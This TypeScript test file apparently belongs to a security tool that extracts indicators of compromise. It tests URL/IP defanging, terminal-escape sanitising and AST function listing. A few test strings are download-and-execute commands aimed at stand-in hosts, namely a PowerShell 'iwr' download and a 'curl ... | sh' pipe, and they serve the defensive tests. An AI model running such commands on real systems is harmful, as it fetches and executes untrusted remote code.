import { test } from 'node:test';
import { strict as assert } from 'node:assert';
import { renderIocValue, locLabel, forEachNamedFunction, sanitizeTerminal, defangText } from '../src/util';
import { parseCode } from '../src/parser';

test('defangText: defangs embedded URL and IP, leaves the rest of the command intact', () => {
  assert.equal(
    defangText('powershell -nop iwr http://evil.example.com/p -OutFile a.exe'),
    'powershell -nop iwr hxxp[://]evil[.]example[.]com/p -OutFile a.exe');
  assert.equal(defangText('ping 8.8.8.8 -n 1'), 'ping 8[.]8[.]8[.]8 -n 1');
  assert.equal(defangText('npm run build v1.2'), 'npm run build v1.2'); // nothing network-like
});

test('renderIocValue: defangs network substrings inside free-text IOC types', () => {
  assert.equal(
    renderIocValue('suspicious-command', 'curl http://c2.example.net/x | sh', true),
    'curl hxxp[://]c2[.]example[.]net/x | sh');
  assert.equal(
    renderIocValue('suspicious-command', 'curl http://c2.example.net/x | sh', false),
    'curl http://c2.example.net/x | sh');
  // credential/opaque types are not free-text and must pass through untouched
  assert.equal(renderIocValue('evm-address', '0xabc', true), '0xabc');
});

test('sanitizeTerminal: escapes ESC, BEL, and other control bytes to visible form', () => {
  assert.equal(sanitizeTerminal('\x1b[31mred\x1b[0m'), '\\x1b[31mred\\x1b[0m');
  assert.equal(sanitizeTerminal('ding\x07'), 'ding\\x07');
  assert.equal(sanitizeTerminal('a\nb\tc'), 'a\\x0ab\\x09c');
  assert.equal(sanitizeTerminal('del\x7f'), 'del\\x7f');
  assert.equal(sanitizeTerminal('csi\x9bK'), 'csi\\x9bK');
});

test('sanitizeTerminal: leaves ordinary and non-ASCII text intact', () => {
  assert.equal(sanitizeTerminal('http://example.com/p'), 'http://example.com/p');
  assert.equal(sanitizeTerminal('café — déjà'), 'café — déjà');
});

test('renderIocValue: defangs only defangable types when enabled', () => {
  assert.equal(renderIocValue('url', 'http://evil.com', true), 'hxxp[://]evil[.]com');
  assert.equal(renderIocValue('url', 'http://evil.com', false), 'http://evil.com');
  assert.equal(renderIocValue('evm-address', '0xabc', true), '0xabc'); // not defangable
});

test('locLabel: line:col, with optional end line', () => {
  assert.equal(locLabel(12, 5), '12:5');
  assert.equal(locLabel(12, 5, 20), '12:5-20');
  assert.equal(locLabel(12, 5, 12), '12:5');   // endLine === line collapses
});

test('forEachNamedFunction: yields declarations, expressions, and arrows', () => {
  const ast = parseCode(
    'function a(){}\nconst b = function(){};\nvar c = () => {};\nlet d = 1;',
    'f.js');
  const found: Record<string, string> = {};
  forEachNamedFunction(ast, ({ name, kind }) => { found[name] = kind; });
  assert.deepEqual(found, { a: 'declaration', b: 'expression', c: 'arrow' });
});
